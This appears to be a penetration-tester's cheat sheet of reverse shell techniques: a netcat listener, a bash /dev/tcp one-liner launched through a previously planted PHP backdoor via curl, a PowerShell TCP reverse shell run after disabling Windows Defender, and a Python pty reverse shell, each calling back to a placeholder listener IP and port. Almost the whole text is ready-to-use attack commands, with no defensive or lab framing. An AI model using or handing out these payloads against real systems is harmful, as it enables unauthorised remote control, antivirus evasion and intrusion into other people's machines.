## Simple php reverse shell:
First, we'll need to set up a listener using netcat.

```nc -nlv -p [PORT]```

We'll need a bash script on our target server next, it should contain the following:

```#!/bin/bash /bin/bash -i >& /dev/tcp/[LISTENER_IP]/[LISTENER_PORT] 0>&1```

Then, upload the script, leverage the simple php backdoor from earlier to allow it to be executed (```chmod 777 script.sh```), and run it via curl or web browser:

```curl http(s)//[TARGET_IP]/[PATH_TO_PHP_BACKDOOR]?cmd=./script.sh```

## /dev/tcp reverse shell:
This requires access to a user on the target system. Set up a listener like the above and from the target machine enter:

```#!/bin/bash /bin/bash -i >& /dev/tcp/[LISTENER_IP]/[LISTENER_PORT] 0>&1```

You should have a reverse shell now.

## Powershell reverse shell:
After deactivating Windows Defender and setting up a listener, enter the following into a command prompt:

```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('[LISTENER_IP]',[LISTENER_PORT]); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```

## Python3 reverse shell:
Again, set up another listener. From a user on the target machine, enter:

```export RHOST="[LISTENER_IP]";export RPORT=[LISTENER_PORT];python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'```